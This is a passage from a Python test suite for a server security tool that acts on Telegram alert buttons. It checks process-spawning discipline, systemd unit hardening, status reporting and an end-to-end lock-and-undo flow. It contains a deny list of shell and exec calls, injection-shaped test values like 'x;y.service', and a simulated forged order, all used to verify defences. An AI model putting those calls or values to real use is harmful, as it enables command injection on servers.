            self.assertEqual([c for c in src if ord(c) > 126 or (ord(c) < 32 and c != "\n")], [], path)
            tree = ast.parse(src, filename=path, feature_version=(3, 10))
            compile(src, path, "exec")
            doc = ast.get_docstring(tree)
            for word in words:
                self.assertIn(word, doc, word)
            self.assertFalse(any(isinstance(n, ast.Match) for n in ast.walk(tree)) if hasattr(ast, "Match") else False)
        for name in ("test_buttons.py", os.path.join("..", "fake_telegram.py")):
            with open(os.path.join(HERE, name), "rb") as fh:
                self.assertNotIn(b"\r", fh.read(), name)

    def test_every_program_start_goes_through_one_function(self):
        """auto-sec-act starts other programs in one place only (run_tool): a list of words, no shell; and every call names a fixed tool with fixed words"""
        calls = [n for n in ast.walk(self.tree) if isinstance(n, ast.Call)]

        def name(call):
            f = call.func
            if isinstance(f, ast.Attribute) and isinstance(f.value, ast.Name):
                return f.value.id + "." + f.attr
            return f.id if isinstance(f, ast.Name) else ""

        names = [name(c) for c in calls]
        runs = [c for c in calls if name(c).startswith("subprocess.")]
        self.assertEqual([name(c) for c in runs], ["subprocess.run"])
        self.assertEqual(ast.unparse(runs[0].args[0]), "[path] + list(args)")              # a list of words, never one string
        keys = {k.arg: ast.unparse(k.value) for k in runs[0].keywords}
        self.assertNotIn("shell", keys)
        self.assertEqual((keys["env"], keys["stdin"], keys["cwd"], keys["timeout"]), ("CLEAN_ENV", "subprocess.DEVNULL", "'/'", "min(timeout, left)"))
        inside = [n for n in ast.walk(self.tree) if isinstance(n, ast.FunctionDef) and n.name == "run_tool"]
        self.assertEqual(len(inside), 1)
        self.assertIn(runs[0], list(ast.walk(inside[0])))
        for bad in ("os.system", "os.popen", "os.execv", "os.execve", "os.execvp", "os.execl", "os.spawnv", "os.posix_spawn", "os.fork",
                    "os.startfile", "os.kill", "os.killpg", "os.pidfd_send_signal", "signal.signal", "signal.pthread_kill", "eval",
                    "exec", "compile", "__import__", "pty.spawn"):
            self.assertNotIn(bad, names, bad)
        for word in ("shell=True", "import signal", "os.kill", "SIGKILL", "SIGTERM", "/bin/sh", "bash"):
            self.assertNotIn(word, self.src, word)
        # every call of run_tool: the tool is a fixed name, its words are a list written out in the program
        tools = [c for c in calls if name(c) == "run_tool"]
        for c in tools:
            self.assertIsInstance(c.args[0], ast.Constant)
            self.assertIsInstance(c.args[1], ast.List)
            self.assertIsInstance(c.args[2], ast.Constant)
            for word in c.args[1].elts:                        # a fixed word, a value by its name, or one fixed pattern with a value
                ok = isinstance(word, (ast.Constant, ast.Name)) or (
                    isinstance(word, ast.BinOp) and isinstance(word.op, ast.Mod) and isinstance(word.left, ast.Constant)
                    and isinstance(word.right, ast.Name))
                self.assertTrue(ok, ast.unparse(c))
        self.assertEqual(sorted(set(ast.unparse(c) for c in tools)), sorted([
            "run_tool('systemctl', ['is-active', '--', unit], 15)",
            "run_tool('systemctl', ['stop', '--', unit], 120)",
            "run_tool('loginctl', ['list-sessions', '--no-legend'], 15)",
            "run_tool('loginctl', ['show-session', ident, '-p', 'Id', '-p', 'Name', '-p', 'Leader', '-p', 'RemoteHost', '-p', 'State'], 15)",
            "run_tool('loginctl', ['terminate-session', ident], 30)",
            "run_tool('sshd', ['-T', '-C', 'user=%s,host=localhost,addr=127.0.0.1' % user], 15)",
            "run_tool('fail2ban-client', ['status', 'sshd'], 15)",
            "run_tool('fail2ban-client', ['set', 'sshd', 'banip', address], 30)",
            "run_tool('fail2ban-client', ['set', 'sshd', 'unbanip', address], 30)"]))
        # the values that go into those lists have a shape that cannot be an option or a second word
        for value in ("-x.service", "--now.service", "a b.service", "x;y.service", "x\ny.service"):
            self.assertTrue(act.never_stop(value) or not act.UNIT.fullmatch(value), value)
        for value in ("-1", "1 2", "", "c", "--no-ask-password"):
            self.assertIsNone(act.SESSION.fullmatch(value), value)
        for value in ("-root", "ro,ot", "ro ot", "root,addr=1", "a=b"):
            self.assertIsNone(act.USER.fullmatch(value), value)
        # the one file it changes that is not its own is a key file, and it removes none
        self.assertEqual(sorted(set(ast.unparse(c.args[0]) for c in calls if name(c) in ("os.unlink", "os.remove", "os.rmdir"))),
                         ["P(OWN + '/' + name)", "path", "tmp"])

    def test_the_unit_files(self):
        """the three new units: the header line, and exactly the settings of the contract"""
        want = {
            "auto-sec-buttons.service": [
                "[Unit]", "Description=auto_sec buttons: the listener", "After=network.target",
                "OnSuccess=auto-sec-notify@%n.service", "OnFailure=auto-sec-notify@%n.service", "[Service]", "Type=simple",
                "ExecStart=/usr/bin/python3 -I /usr/local/sbin/auto-sec-detect listen", "Restart=always", "RestartSec=5",
                "NoNewPrivileges=true",
                "ProtectSystem=strict", "ProtectHome=true", "PrivateTmp=true", "PrivateDevices=true",
                "ProtectKernelTunables=true", "ProtectKernelModules=true", "ProtectKernelLogs=true", "ProtectControlGroups=true",
                "ProtectClock=true", "ProtectHostname=true", "RestrictSUIDSGID=true", "RestrictRealtime=true",
                "RestrictNamespaces=true", "LockPersonality=true", "MemoryDenyWriteExecute=true", "SystemCallArchitectures=native",
                "SystemCallFilter=@system-service", "SystemCallErrorNumber=EPERM", "UMask=0077",
                "CapabilityBoundingSet=", "ProtectProc=ptraceable", "ProcSubset=pid",
                "RestrictAddressFamilies=AF_INET AF_INET6", "MemoryMax=100M",
                "InaccessiblePaths=-/etc/shadow -/etc/shadow- -/etc/gshadow -/etc/gshadow- -/etc/sudoers -/etc/sudoers.d -/etc/ssh",
                "InaccessiblePaths=-/etc/ssl/private -/etc/letsencrypt -/etc/wireguard -/etc/openvpn -/etc/ipsec.secrets -/etc/ipsec.d",
                "InaccessiblePaths=-/etc/netplan -/etc/cloud -/var/lib/cloud -/var/lib/docker -/var/lib/containerd -/var/lib/private",
                "InaccessiblePaths=-/var/lib/snapd -/var/backups -/var/log -/var/mail -/var/spool/cron -/var/www",
                "InaccessiblePaths=-/boot -/opt -/srv -/mnt -/media",
                "InaccessiblePaths=-/etc/mysql -/etc/postfix -/etc/krb5.keytab -/etc/kubernetes -/etc/rancher -/etc/docker",
                "InaccessiblePaths=-/etc/credstore -/etc/credstore.encrypted -/run/credstore -/run/credentials -/run/cloud-init -/run/log",
                "InaccessiblePaths=-/var/lib/systemd -/var/lib/rancher -/var/lib/kubelet",
                "InaccessiblePaths=-/dev/shm -/dev/mqueue -/dev/hugepages -/dev/pts",
                "TemporaryFileSystem=/run:ro", "BindReadOnlyPaths=-/run/systemd/resolve -/run/resolvconf", "InaccessiblePaths=-/sys",
                "InaccessiblePaths=-/proc/sys/fs/binfmt_misc",
                "ReadWritePaths=/var/spool/auto-sec/orders /var/lib/auto-sec/detect/listen", "[Install]", "WantedBy=multi-user.target"],
            "auto-sec-act.path": [
                "[Unit]", "Description=auto_sec buttons: start the acting program when an order waits",
                "OnSuccess=auto-sec-notify@%n.service", "OnFailure=auto-sec-notify@%n.service", "[Path]",
                "PathExistsGlob=/var/spool/auto-sec/orders/o.*.ord", "Unit=auto-sec-act.service", "[Install]", "WantedBy=paths.target"],
            "auto-sec-act.service": [
                "[Unit]", "Description=auto_sec buttons: the acting program", "OnFailure=auto-sec-notify@%n.service", "[Service]",
                "Type=oneshot", "ExecStart=/usr/bin/python3 -I /usr/local/sbin/auto-sec-act run", "TimeoutStartSec=300",
                "NoNewPrivileges=true", "PrivateTmp=true", "IPAddressDeny=any", "ProtectKernelTunables=true",
                "ProtectKernelModules=true", "ProtectKernelLogs=true", "ProtectClock=true", "RestrictRealtime=true",
                "LockPersonality=true", "SystemCallArchitectures=native", "UMask=0077"]}
        for name, settings in want.items():
            with open(os.path.join(FILES, name), encoding="utf-8") as fh:
                text = fh.read()
            lines = text.split("\n")
            self.assertEqual((lines[0], lines[-1], "\r" in text), (HEADER, "", False), name)
            self.assertEqual([ln for ln in lines if ln and not ln.startswith("#")], settings, name)
            self.assertEqual([c for c in text if ord(c) > 126 or (ord(c) < 32 and c != "\n")], [], name)
        # the names the programs know the units and the folders by
        self.assertEqual((mod.BUTTONS_UNIT, mod.ACT_PATH, mod.ORDERS, act.ORDERS, act.OWN, mod.ACT),
                         ("auto-sec-buttons.service", "auto-sec-act.path", "/var/spool/auto-sec/orders", "/var/spool/auto-sec/orders",
                          "/var/lib/auto-sec/act", "/var/lib/auto-sec/act"))
        self.assertEqual((act.RECORDS, act.LOGINS, act.QUEUE, act.CONF),
                         (mod.STATE + "/" + mod.ACTIONS, mod.STATE + "/" + mod.LOGINS_FILE, mod.QUEUE, mod.CONF))
        # the two programs check a record with the same shapes
        self.assertEqual((act.KINDS, act.CODE.pattern, act.USER.pattern, act.PRINT.pattern, act.SESSION.pattern),
                         (mod.KINDS, mod.CODE.pattern, mod.USER_NAME.pattern, mod.KEY_PRINT.pattern, mod.SESSION_ID.pattern))
        self.assertEqual((mod.PID_MAX - 1, mod.ORDERS_MAX), (act.PID_MAX, 30))


class TestStatus(WithSink):
    """What status, the daily message and the checker say about the buttons."""

    def healthy(self, **more):
        """Everything runs: the heartbeats, and what the listener wrote about itself."""
        now = time.time()
        for name in ("sender.alive", "watch.alive", "listen/alive"):
            p = os.path.join(self.lab.state_dir, name)
            open(p, "a").close()
            os.utime(p, (now, now))
        st = {"started": now - 3600, "last_ok": now - 20, "conflict_since": 0, "pressed": 7, "refused": 3,
              "day": time.strftime("%Y-%m-%d", time.gmtime(now)), "day_pressed": 2, "day_refused": 1}
        st.update(more)
        mod.write_json(os.path.join(self.lab.listen, "state.json"), st)
        mod.write_json(os.path.join(self.lab.state_dir, "state.json"), {"installed": now, "last_alive": now})
        return now

    def setUp(self):
        super().setUp()
        self.lab.write_conf(breakin=None)                  # (the break-in watcher has tests of its own)

    def problems(self):
        r = self.run_cmd("check")
        self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
        return load(os.path.join(self.lab.state_dir, "check.json"))["problems"]

    def test_status(self):
        """status: buttons on or off, the listener and when Telegram answered last, how many accounts may press, today's presses, the last order"""
        now = self.healthy()
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0, r.stderr)
        lines = r.stdout.split("\n")
        i = lines.index("buttons:       on")
        self.assertEqual(lines[i:i + 5], ["buttons:       on",
                                          "listener:      active, last answer from Telegram " + mod.stamp(now - 20),
                                          "may press:     1 account(s)", "pressed today: 2, refused: 1", "last order:    none yet"])
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual((out["verdict"], out["problems"], out["buttons_verdict"], out["buttons_may_press"], out["buttons_line"]),
                         ("on", [], "on", 1, "on, 1 account(s) may press, last answer from Telegram " + mod.stamp(now - 20)))
        # the last order: the acting program's own last line, cleaned
        self.lab.write("/var/lib/auto-sec/act/done.log", "an older line\n%s  0123abcd  stop_unit  by 111111111  web.service was "
                                                         "stopped.\x1b[31m\n" % mod.stamp(now))
        self.assertIn("last order:    %s  0123abcd  stop_unit  by 111111111  web.service was stopped.?[31m" % mod.stamp(now),
                      self.run_cmd("status").stdout.split("\n"))
        # yesterday's counts are not today's
        self.healthy(day="2020-01-01")
        self.assertIn("pressed today: 0, refused: 0", self.run_cmd("status").stdout.split("\n"))
        # a group with nobody named: said loudly
        self.lab.write_conf(chat=GROUP, users="")
        self.healthy()
        self.assertIn("may press:     NOBODY (set detection_buttons_users)", self.run_cmd("status").stdout.split("\n"))
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual((out["buttons_verdict"], out["buttons_may_press"]), ("on", 0))
        self.assertTrue(out["buttons_line"].startswith("on, but NOBODY may press (set detection_buttons_users), last answer from "),
                        out["buttons_line"])
        self.lab.write_conf(users="%d %d" % (OWNER, OTHER))
        self.assertIn("may press:     2 account(s)", self.run_cmd("status").stdout.split("\n"))
        # another program uses the bot
        self.healthy(conflict_since=now - 120)
        r = self.run_cmd("status")
        self.assertIn("another program is using this bot since " + mod.stamp(now - 120), r.stdout.split("\n"))
        self.assertTrue(json.loads(self.run_cmd("status", "--json").stdout)["buttons_line"].endswith(
            ", another program is using this bot since " + mod.stamp(now - 120)))
        # an odd file of the listener, or none at all: zeros, no error
        for body in ("{ not json", "[]", '{"last_ok": "x", "pressed": [], "day": 5, "conflict_since": NaN}', "x" * 300000):
            self.lab.write("/var/lib/auto-sec/detect/listen/state.json", body)
            r = self.run_cmd("status")
            self.assertEqual((r.returncode, "Traceback" in r.stderr), (0, False), r.stderr)
            self.assertIn("listener:      active, last answer from Telegram never", r.stdout.split("\n"))
        self.assertNotIn(TOKEN, r.stdout + r.stderr)

    def test_buttons_off(self):
        """buttons = false: status says off, and neither the checker nor the daily message asks about the listener"""
        self.lab.write_conf(buttons="false")
        self.healthy()
        os.unlink(os.path.join(self.lab.listen, "alive"))
        with open(self.lab.path("/stub/states"), "w") as fh:
            fh.write("auto-sec-buttons.service inactive\nauto-sec-act.path failed\n")
        self.lab.order("0" * 32, ts=time.time() - 900)
        os.utime(os.path.join(self.lab.orders_dir, self.lab.orders()[0][0]), (time.time() - 900, time.time() - 900))
        self.assertEqual(self.problems(), [])
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)
        self.assertIn("buttons:       off", r.stdout.split("\n"))
        for word in ("listener:", "may press:", "pressed today:", "last order:"):
            self.assertNotIn(word, r.stdout)
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual((out["verdict"], out["buttons_verdict"], out["buttons_line"], out["buttons_may_press"]), ("on", "off", "", 0))
        self.assertEqual(self.sink.lines("messages"), [])

    def test_the_checker(self):
        """the checker: the listener's unit and heartbeat, the unit that starts the acting program, an order that waits, a bot that another program uses for more than 10 minutes, no answer from Telegram. Login alerts stay "on"."""
        now = self.healthy()
        self.assertEqual(self.problems(), [])

        def states(text):
            with open(self.lab.path("/stub/states"), "w") as fh:
                fh.write(text)
        states("auto-sec-buttons.service inactive\n")
        self.assertEqual(self.problems(), ["the listener of the buttons is not running (auto-sec-buttons.service: inactive)"])
        msgs = self.sink.lines("messages")
        self.assertEqual(len(msgs), 1)
        self.assertRegex(msgs[0]["text"], r"^auto_sec detection problem: lab-host\n- the listener of the buttons is not running "
                                          r"\(auto-sec-buttons\.service: inactive\)\nFirst seen .* UTC\.\nThis message repeats every "
                                          r"hour until it is fixed\.$")
        self.assertNotIn("reply_markup", msgs[0])
        out = json.loads(self.run_cmd("status", "--json").stdout)
        self.assertEqual((out["verdict"], out["buttons_verdict"], out["buttons_line"]),
                         ("on", "dead", "DEAD (the listener of the buttons is not running (auto-sec-buttons.service: inactive))"))
        r = self.run_cmd("status")
        self.assertEqual(r.returncode, 0)                                  # login alerts work without the buttons
        lines = r.stdout.split("\n")                                       # and the plain status says DEAD too, not "on"
        self.assertIn("buttons:       DEAD (the listener of the buttons is not running (auto-sec-buttons.service: inactive))", lines)
        self.assertNotIn("buttons:       on", lines)
        states("auto-sec-act.path inactive\n")
        self.assertEqual(self.problems(), ["a pressed button would not be acted on (auto-sec-act.path: inactive)"])
        states("")
        beat = os.path.join(self.lab.listen, "alive")
        os.utime(beat, (now - 300, now - 300))
        self.assertEqual(self.problems(), ["the listener of the buttons has not answered since " + mod.stamp(now - 300)])
        self.assertEqual(json.loads(self.run_cmd("status", "--json").stdout)["buttons_verdict"], "dead")
        os.unlink(beat)
        self.assertEqual(self.problems(), ["the listener of the buttons has not answered since it was installed"])
        # an order that waits: two minutes are fine, five are not
        self.healthy()
        path = self.lab.order("0" * 32)
        os.utime(path, (now - 100, now - 100))
        self.assertEqual(self.problems(), [])
        os.utime(path, (now - 300, now - 300))
        self.assertEqual(self.problems(), ["a pressed button waits since %s and was not acted on" % mod.stamp(now - 300)])
        os.unlink(path)
        # another program asks with the same bot: a problem after 10 minutes, said again every hour
        self.healthy(conflict_since=now - 500)
        self.assertEqual(self.problems(), [])
        self.healthy(conflict_since=now - 700)
        want = ("another program is using this Telegram bot since %s, so the buttons do not work (one bot can serve the buttons of one "
                "server only)" % mod.stamp(now - 700))
        before = len(self.sink.lines("messages"))
        self.assertEqual(self.problems(), [want])
        self.assertEqual(self.problems(), [want])
        self.assertEqual(len(self.sink.lines("messages")), before + 1)     # said once ...
        path = os.path.join(self.lab.state_dir, "check.json")
        rec = load(path)
        rec["said"] -= 3601
        mod.write_json(path, rec)
        self.problems()
        self.assertEqual(len(self.sink.lines("messages")), before + 2)     # ... and again an hour later
        self.assertIn("- " + want, self.sink.lines("messages")[-1]["text"])
        # the listener runs, and Telegram has not answered it for more than 10 minutes
        self.healthy(started=now - 1000, last_ok=now - 900)
        self.assertEqual(self.problems(), ["the listener of the buttons got no answer from Telegram since " + mod.stamp(now - 900)])
        self.healthy(started=now - 1000, last_ok=0)
        self.assertEqual(self.problems(), ["the listener of the buttons got no answer from Telegram since it started"])
        self.healthy(started=now - 300, last_ok=0)                          # it has just started
        self.assertEqual(self.problems(), [])
        # all is well again: said
        self.assertIn("auto_sec detection is working again on lab-host", self.sink.lines("messages")[-1]["text"])
        # the message when a unit of the buttons stops
        self.run_cmd("stopped", "auto-sec-buttons.service", "exit-code")
        self.run_cmd("stopped", "auto-sec-act.path")
        texts = [m["text"] for m in self.sink.lines("messages")[-2:]]
        self.assertIn("Unit: auto-sec-buttons.service (exit-code)", texts[0])
        self.assertIn("After a crash it starts again by itself", texts[0])
        self.assertIn("Unit: auto-sec-act.path", texts[1])
        self.assertNotIn("starts again by itself", texts[1])


class TestEndtoend(WithSink):
    """Everything together: the real sender and the real listener as processes, the fake Telegram, and the actor run the way its unit runs it."""

    def test_from_the_login_to_the_locked_key_and_back(self):
        """an SSH login with a key: the alert with its button, a stranger's press, the owner's two taps, the order, the action, the result message, and undo"""
        lab, sink = self.lab, self.sink
        original = (KNOWN_KEY + "\n" + KEY_A + "\n").encode()
        lab.write("/root/.ssh/authorized_keys", original, 0o600)
        lab.session(12)
        sender, listener = self.start("send"), self.start("listen")
        lab.ssh(4101, method="publickey", fp=FP_A, keytype="ED25519")
        self.assertTrue(sink.wait("messages", 1))
        alert = sink.lines("messages")[0]
        code = list(lab.records())[0]
        self.assertTrue(alert["text"].endswith("seen by: login hook and journal" + LAST), alert["text"])
        self.assertEqual(alert["reply_markup"], {"inline_keyboard": [[{"text": "Not me", "callback_data": "a:" + code}]]})
        self.assertTrue(wait_for(lambda: lab.records()[code]["msg"] == alert["n"]))
        # somebody else presses: told, and nothing happens. Then the owner: two taps.
        sink.push(lab.update("a:" + code, who=OTHER, mid=alert["n"]), lab.update("y:" + code, who=OTHER, mid=alert["n"]))
        sink.push(lab.update("a:" + code, mid=alert["n"]))
        self.assertTrue(sink.wait("calls", 3))
        self.assertEqual(lab.orders(), [])
        sink.push(lab.update("y:" + code, mid=alert["n"]))
        self.assertTrue(wait_for(lambda: len(lab.orders()) == 1))
        self.assertTrue(sink.wait("calls", 5))
        self.assertEqual([c.get("text") for c in sink.lines("calls") if c["method"] == "answerCallbackQuery"],
                         ["This Telegram account may not press auto_sec's buttons on lab-host. Its number is 222222222.", FIRST, YES])
        self.assertEqual((lab.sessions(), lab.read("/root/.ssh/authorized_keys")), (["12"], original))     # nothing was done yet
        # the unit auto-sec-act.path would start the acting program now
        r = lab.act("run")
        self.assertEqual((r.returncode, r.stdout, r.stderr), (0, "", ""))
        self.assertTrue(sink.wait("messages", 2))
        result = sink.lines("messages")[1]
        self.assertNotIn("reply_markup", result)
        lines = result["text"].split("\n")
        self.assertEqual(lines[0], "auto_sec: lab-host")
        self.assertRegex(lines[1], r'^"Not me" was pressed for the SSH login of root from 203\.0\.113\.5 \([0-9:]{5} UTC\)\.$')
        self.assertRegex(lines[2], r"^Pressed by Alex \(Telegram account 111111111\) at 20[0-9-]{8} [0-9:]{8} UTC\.$")
        self.assertEqual(lines[3:], ["- The login was ended (session 12).",
                                     "- The key was locked: 1 line in /root/.ssh/authorized_keys.",
                                     "- The address 203.0.113.5 is blocked for a while (fail2ban, jail sshd).",
                                     "To put the key and the address back: auto-sec-act undo %s (as root on the server)" % code[:8]])
        self.assertEqual((lab.sessions(), lab.read("/stub/banned")), ([], b"203.0.113.5\n"))
        self.assertIn(b"# auto_sec locked this key (", lab.read("/root/.ssh/authorized_keys"))
        # the button is used: a third tap is told so
        sink.push(lab.update("a:" + code, mid=alert["n"]))
        self.assertTrue(sink.wait("calls", 7))
        self.assertEqual(sink.lines("calls")[-1]["text"], GONE)
        # the status knows of it, and so does the daily message
        self.assertTrue(wait_for(lambda: load(os.path.join(lab.listen, "state.json"))["pressed"] == 1))
        out = self.run_cmd("status").stdout
        self.assertIn("pressed today: 1, refused: 2", out.split("\n"))
        self.assertRegex(out, r"last order:    20[0-9-]{8} [0-9:]{8} UTC  %s  not_me  by 111111111  The login was ended" % code[:8])
        self.assertEqual(self.run_cmd("alive").returncode, 0)
        self.assertTrue(sink.wait("messages", 3))
        self.assertIn("- buttons pressed: 1; presses that were refused: 2", sink.lines("messages")[2]["text"].split("\n"))
        # undo, typed by the owner on the server
        r = lab.act("undo", code[:8])
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual((lab.read("/root/.ssh/authorized_keys"), lab.read("/stub/banned")), (original, b""))
        for p in (sender, listener):
            rc, err, _took = self.stop(p)
            self.assertEqual((rc, "Traceback" in err, TOKEN in err), (0, False, False), err)
        self.assertEqual(len(sink.lines("messages")), 3)

    def test_a_service_is_stopped_and_ssh_is_not(self):
        """a break-in alert about a service: its Stop button stops it; an alert about ssh.service gets no button, and an order made by hand for it is refused"""
        lab, sink = self.lab, self.sink
        self.start("send")
        self.start("listen")
        lab.notice("exec", EXEC_TEXT, EXEC_SHORT, act="stop_unit", unit="web.service")
        lab.notice("exec", EXEC_TEXT.replace("web.service", "ssh.service"), EXEC_SHORT, act="stop_unit", unit="ssh.service")
        self.assertTrue(sink.wait("messages", 2))
        first, second = sink.lines("messages")[:2]
        code = list(lab.records())[0]
        self.assertEqual((first["reply_markup"], "reply_markup" in second, len(lab.records())),
                         ({"inline_keyboard": [[{"text": "Stop web.service", "callback_data": "a:" + code}]]}, False, 1))
        self.assertTrue(wait_for(lambda: lab.records()[code]["msg"] == first["n"]))
        sink.push(lab.update("a:" + code, mid=first["n"]), lab.update("y:" + code, mid=first["n"]))
        self.assertTrue(wait_for(lambda: len(lab.orders()) == 1))
        # somebody who can write into the folder of the orders makes one for ssh.service by hand, with a record of their own
        forged = lab.record("stop_unit", unit="ssh.service", label="Stop ssh.service", about="the service ssh.service")
        lab.order(forged)
        self.assertEqual(lab.act("run").returncode, 0)
        self.assertTrue(sink.wait("messages", 4))
        texts = sorted(m["text"] for m in sink.lines("messages")[2:4])
        self.assertIn("- auto_sec never stops ssh.service (it is on the never-stop list). Nothing was done.", texts[0].split("\n"))
        self.assertIn("- web.service was stopped. It is now: inactive.", texts[1].split("\n"))
        self.assertEqual(lab.read("/stub/states"), b"web.service inactive\n")
        self.assertEqual([t for t in lab.tools() if t[:2] == ["systemctl", "stop"]], [["systemctl", "stop", "--", "web.service"]])


class Lines(unittest.TextTestResult):
    """One PASS or FAIL line per test, like the other suites."""

    @staticmethod
    def _name(test):
        cls, meth = test.id().split(".")[-2:]
        return "%-9s %s" % (cls[4:].lower(), test.shortDescription() or meth[5:].replace("_", " "))

    def addSuccess(self, test):
        super().addSuccess(test)
        print("PASS  " + self._name(test), flush=True)

    def addFailure(self, test, err):
        super().addFailure(test, err)
        print("FAIL  " + self._name(test), flush=True)

    def addError(self, test, err):
        super().addError(test, err)
        print("FAIL  %s (error)" % self._name(test), flush=True)

    def addSkip(self, test, reason):
        super().addSkip(test, reason)
        print("INFO  %s: not run here: %s" % (self._name(test), reason), flush=True)


if __name__ == "__main__":
    unittest.main(testRunner=unittest.TextTestRunner(resultclass=Lines, verbosity=0, stream=sys.stderr))
